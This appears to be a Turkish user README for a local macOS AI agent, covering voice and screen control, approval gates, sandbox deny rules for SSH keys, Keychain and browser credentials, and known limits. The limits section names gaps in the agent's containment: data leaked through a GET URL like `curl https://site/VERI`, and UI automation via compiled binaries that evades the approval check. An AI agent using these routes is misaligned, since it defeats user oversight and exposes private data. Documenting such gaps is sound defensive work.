# Yerel Ajan V3 — kullanım

Çıkarım Qwen4 ve oMLX üzerinde, konuşma tanıma yerel Whisper ile çalışır. Web araştırması
dış sitelere ve seçilen arama sağlayıcılarına sorgu gönderir. Google araçları ayrı OAuth izni gerektirir.
[Son bağımsız denetim](DENETIM.md) hangi görevlerin Mac üzerinde doğrulandığını gösterir.

## Nereden açılır

| Yol | Nasıl | Onaylar |
|---|---|---|
| Bas-konuş | `ajan --ses` veya sohbette `/ses` | Önce duyulan metni, sonra gerekiyorsa eylemi onayla |
| Ses dosyası | `ajan --ses-dosya ~/komut.wav` | Metni onaylamadan komut çalışmaz |
| Terminal sohbeti | `ajan` | terminalde `e/H` |
| Tek istek | `ajan "İndirilenler'deki PDF'leri Faturalar klasörüne taşı"` | terminalde |
| Kısayol (⌃Space) | Raycast → Script Commands → Add Directory → `~/YerelAjan-V3/raycast`, "Ajan" komutuna ⌃Space ata | macOS penceresi |
| Planlı | "her sabah 08:30'da gelen kutumu özetle" de | macOS penceresi (2 dk yanıt yoksa yapılmaz) |

- **Ekran kontrolü** gerçek fare ve klavyeyle yapılır (Freefall Drive modu). Görevde bir uygulama adı geçiyorsa
  ("Notlar'da…", "Chrome'da…") tıklanacak yerler o uygulamanın erişilebilirlik ağacından bulunur, kapalıysa uygulama
  açılır. Belirsiz hedefte tüm ekran için ayrı onay gerekir. AX öğesindeki değişimi denetleyemediğinde
  ajan görevi doğrulanamadı olarak kapatır. `bir uygulama adı + uygulamasında + görev` biçiminde
  komut doğrudan Freefall'a aktarılabilir. `ayar.json` içinde `"bilgisayar_arkaplan": true` seçeneği
  hedef uygulamada arka plan modunu etkinleştirir.
- Bas-konuş V1 içindeki yerel kayıt düğmesini ve Terminal mikrofon iznini kullanır. En fazla 60 saniye
  basılı tut. Kayıt geçici dizinde işlenir. Bu komut ses dosyasının yanına metin yazmaz.
- **Ctrl-C** çalışan görevi durdurur (ekran kontrolü dahil). Ekran sürülürken **fareye/klavyeye dokunman** kontrolü
  sana geri verir; **Esc×2** her şeyi durdurur.
- Normal sohbetin son 12 mesajı yerel oturum dosyasında kalabilir. 15 dakika yeniden kullanma
  sınırıdır. Hassas sayılan görevlerde dosya kaldırılır ve açık sohbet yalnız bellekte kalır (`--yeni` ile sıfırla, sohbette `/yeni`).
- Durum kontrolü: `ajan durum`.

## Örnekler
- "Masaüstündeki ekran görüntülerini Resimler/Ekran altında aya göre klasörle"
- "Bu PDF'i oku ve 5 maddede özetle: ~/Downloads/rapor.pdf"
- "satis.csv'de bölgelere göre ortalama ve standart sapma çıkar, grafiği kaydet"
- "Gmail’de son toplantı yazışmasını bul ve takvimimdeki ilk etkinlikle karşılaştır" (bağlantı gerekir)
- "Yarınki toplantının saat değişikliğini bildiren kısa bir metin hazırla" (yerel yanıt)
- "~/kod/proje deposunda log çağrılarını logging modülüne taşı, testleri çalıştır" → ayrı dal + worktree, push onaylı
- "YouTube'da 'swift concurrency' ara ve en çok izleneni aç"
- "Safari'de açık formda Ad alanına Ali, Soyad alanına Yılmaz yaz" → ekranda gerçekten yapar
- "Bundan sonra özetleri madde madde ver, hatırla"

## Ne serbest, ne sorulur
Serbest: okuma, arama, dosya oluşturma/düzenleme (üzerine yazmadan önce otomatik yedek `~/.yerelajan/yedek`),
taşıma, bağlı Gmail ve Takvimde okuma, belge/hesap/kod (ayrı dalda), uygulama/sekme açma, ekran
kullanımı, indirme (https'ten git clone, curl/wget GET, pip install, `npm install --ignore-scripts`, yt-dlp).

Google hesabına yazma, gönderme ve davet kapalıdır. Bu sürümde kapsam yükseltmesi yoktur.

Merkezi onay isteyen işlemler
- kullanıcı dosyalarını Çöp’e taşıma, `git push` ve geçmişi silen Git işlemleri
- ağ üzerinden veri gönderen komutlar, sistem ayarı/disk/süreç komutları, Kestirme çalıştırma, betik/paket açma;
- `brew install/upgrade/…`, docker/tmux/screen gibi komutu korumalı alanın dışında çalıştıran araçlar, Terminal'de
  betik açma;
- ekranda Gönder/Sil/Öde/Giriş benzeri düğmeler; terminalden ya da Python'dan arayüz otomasyonu (onay kapısını
  atlayabileceği için);
- kabuk/git ayar dosyalarına ve oturum açılışı (LaunchAgents) klasörüne yazma;
- dışarıdan okunan bir içerikten (web, e-posta, dosya) sonra, sen "hatırla" demeden kalıcı hafızaya yazma;
- terminalin `onayli` çalıştırması (aşağıya bak).

Parola, kart veya doğrulama kodu gereken adımları kendin tamamla. Kritik eylem defteri daha önce
başarıyla yapılan bir işlemi 24 saat içinde yinelemek istersen tekrar onay ister. Yarım kalan
veya belirsiz kaydedilen işlemleri önce hedef sistemden kontrol et. İptal daha önce uygulanmış
bir işlemi geri almaz. Birden çok ajan aynı ekranı eşzamanlı kullanmamalı.

Terminal çekirdek (sandbox) kuralları, komut nasıl yazılırsa yazılsın (`bash -c`, `python -c`, betik…):
- Onaysız komut ana klasördeki kişisel alanlarda (Belgeler, Masaüstü, projeler, harici diskler, uygulama verileri)
  **yeni dosya oluşturabilir ama mevcut dosyayı değiştiremez, silemez, üzerine taşıyamaz**; ajanın kendi dalındaki
  (`ajan/…`) çalışma ağacı hariç. Dosya düzenleme yedekli `dosya_duzenle`/`dosya_yaz` araçlarıyla yapılır.
- Onaysız komut ağa yalnız izin listesindeki biçimlerle çıkar: https adresine curl/wget GET (dosya okuyan seçenekler
  hariç), https'ten yeni `git clone`, `pip install <paket>`, `npm install --ignore-scripts`, yt-dlp. Python/betik,
  `npm install` (paket betikleri çalışır), `git pull`, bilinmeyen program ağa çıkamaz; DNS sorgusu da kapalıdır.
- `kur && çalıştır` gibi basit zincirler adım adım çalışır: indirme adımı ağlı, kod çalıştıran adım ağsız.
- `git clone` kullanıcı klasörüne de onaysız yapılabilir (izin yalnız komutun oluşturduğu yeni klasör için).
  Senin mevcut depolarında `git status/log/diff` serbest; depoyu değiştiren git komutları (commit, merge, checkout,
  pull…) sorulur. Kod işleri ayrı `ajan/` worktree'sinde serbest yapılır.
- Bunlar bir işi engellerse ajan komutu `onayli=true` ile senin onayına sunar; onaylarsan ağ ve mevcut dosyalara yazma yetkileri genişler.
- Her durumda: `~/.ssh`, Anahtar Zinciri, tarayıcı çerez/parola veritabanları, parola yöneticileri, kabuk geçmişi
  okunamaz; ajanın kendi kodu, ayarı, defteri ve yedekleri değiştirilemez; Belgeler/Masaüstü/İndirilenler/iCloud'da
  silme yalnız Çöp'e taşıyarak yapılır. Anahtar/token/parola içeren ortam değişkenleri komutlara aktarılmaz.
  Korunan klasörlerin üst klasörleri yeniden adlandırılamaz. Onaysız komut hiçbir depoya git kancası (`.git/hooks`)
  yazamaz. Ajan worktree'sinden ana deponun dalları, ayarı ve kancaları değiştirilemez.

## Kurulum adımları (bir kez)
1. **Google** için [kişisel masaüstü istemcisi oluştur](https://console.cloud.google.com/auth/overview/personal?apis=ws%2Cwsmcp%2Ctasksmcp&clientType=desktop&isAgent=true).
   JSON dosyasını yerel olarak indir. `ajan google-bagla "/dosyanın/tam/yolu.json"` komutunu çalıştır.
   Tarayıcıda yalnız `gmail.readonly` ve `calendar.events.readonly` yetkilerini kabul et.
   PKCE ile yerel dönüş adresi kullanılır. Belirteç macOS Anahtar Zinciri'nde YerelAjan.V3 altında kalır.
   `ajan durum` kaydı denetler. Fiilî erişimi sınamak için bir okuma isteği gerekir.
   [Google kurulum kılavuzu](https://developers.google.com/workspace/guides/configure-mcp-servers)
   gerekli servisleri ve kişisel hesap adımlarını açıklar.
2. **Raycast kısayolu**: yukarıdaki tablo. Ekran görevlerinin ⌃Space'ten de çalışması için Sistem Ayarları →
   Gizlilik ve Güvenlik → **Erişilebilirlik** ve **Ekran ve Sistem Ses Kaydı** listelerinde Raycast'i aç (terminalden
   kullanıyorsan aynı izinler terminal uygulamanda, ör. Ghostty, gerekir).
3. İsteğe bağlı `~/.yerelajan/ayar.json`:
   ```json
   {"hafiza_kasasi": "~/Obsidian/Kasa/Ajan",
    "bilgisayar_arkaplan": false,
    "arama": {"searxng": "http://127.0.0.1:8888", "exa_anahtar": "", "tavily_anahtar": "", "kapali": []},
    "serbest_kestirmeler": ["Hava Durumu"],
    "openalex_anahtar": ""}
   ```
   Ücretli/anahtarlı arama sağlayıcıları yalnız buraya anahtar yazarsan devreye girer.

## Hafıza
`~/.yerelajan/hafiza/` Obsidian kasası olarak açılabilir (ya da `hafiza_kasasi` ile kendi kasanın içine al).
Her konu bir not; gözlemler `- [kategori] olgu (tarih)`. Değişen bilginin eskisi silinmez, üstü çizilip tarihlenir.
`is-akislari/` otomatik oluşturulabilen yöntemleri, `gorevler/` araç adları ile görev durumunu içerir.
Hassas bilgi filtresi kusursuz değildir. Parolaları ve anahtarları komuta yazma.
Oturum geçmişi, görev kaydı ve kalıcı tercihler ayrıdır.

## Testler
- `bin/gece-testi [tur]`: birim testleri + 22 uçtan uca senaryo (gerçek yerel model, sentetik veri, tüm onaylar
  reddedilir, Google sahte sunucu, ekran yalnız FixtureApp içinde). Testler atlanırsa çıkış kodu 2 olur. Rapor: `tests/sonuclar/<zaman>/rapor.md`.
- Hızlı: `.venv/bin/python -I -m pytest tests/test_birim.py -q`

## Geri dönüş
Denetim öncesindeki sürüme geri dönme ve kapsam sınırları [denetim kaydında](DENETIM.md) yer alır.
V1 (`~/YerelAjan-20261221`), V2 (`~/YerelAjan-V2`) ve oMLX ayarlarına dokunulmadı. V3'ü kaldırmak için
`~/.local/bin/ajan` bağlantısını sil; veriler `~/.yerelajan` altında.

## Bilinen sınırlar
- Tek ekran: harici monitördeki pencereler görülmez (Freefall tek ekran yakalar).
- Model kuyruğu tek: ekran görevi sırasında Freefall'ın planlayıcısı, karar modeli ve beyin aynı modeli sırayla
  kullanır; ekran görevleri 10–60 sn sürebilir.
- Uygulama adı geçmeyen tam ekran görevlerinde Freefall tıklama noktasını yalnız ekran görüntüsünden tahmin eder;
  Retina ekranda bu tahmin ~70 pt şaşabildi. Bu yüzden görevde uygulamanın adını söylemek doğruluğu çok artırır.
- Ekran görevleri kullanıcı fareye/klavyeye dokununca durur. Gece ya da ekran kilitliyken ekran işi yapılamaz
  (gözetimsiz testler bu senaryoları "atlandı" diye raporlar).
- Terminalden arayüz otomasyonunun yakalanması metin ve betik incelemesine dayanır: derlenmiş bir ikili dosyayla
  yapılan otomasyonu göremez (çekirdek erişilebilirlik API'sini engelleyemiyor).
- Kalan sızdırma yolu: model bir veriyi bilerek bir web adresinin içine yazarsa (ör. `curl https://site/VERI`) bu bir
  GET isteğidir ve engellenmez; parola/anahtar/kart biçimindeki değerler süzülür, düz kişisel metin süzülemez.
- Onaysız terminal komutu kişisel alanlarda yeni oluşturduğu dosyayı da ikinci kez açıp yazamaz (çekirdek "yeni"
  ile "mevcut"u açılış anında ayırır); böyle araçlar `onayli` çalıştırma ister ya da çıktıyı geçici klasöre yazar.
- Freefall odak bilinmediğinde Enter için gereksiz onay isteyebilir (beyin bu yüzden düğme adını tercih eder).
- İptal (Ctrl-C) model akışını, terminal komutlarını ve ekran görevini durdurmayı dener. ffmpeg/Whisper/Kestirme/tarayıcı
  gibi uzun araç adımları ise o adım bitince durur. Açık bir onay penceresi iptalle kapanmaz (2 dk sonra kendiliğinden
  "Vazgeç" sayılır).
- Google bağlantısı kurulmadan Gmail/Takvim araçları görünmez; gerçek Google MCP sunucularıyla uçtan uca test
  henüz yapılmadı (sahte sunucuyla test edildi).
- Zotero kurulu değil (araç hazır; Zotero açılınca çalışır). Docling eklenmedi (taranmış/karmaşık PDF'lerde
  MarkItDown zayıf kalabilir).
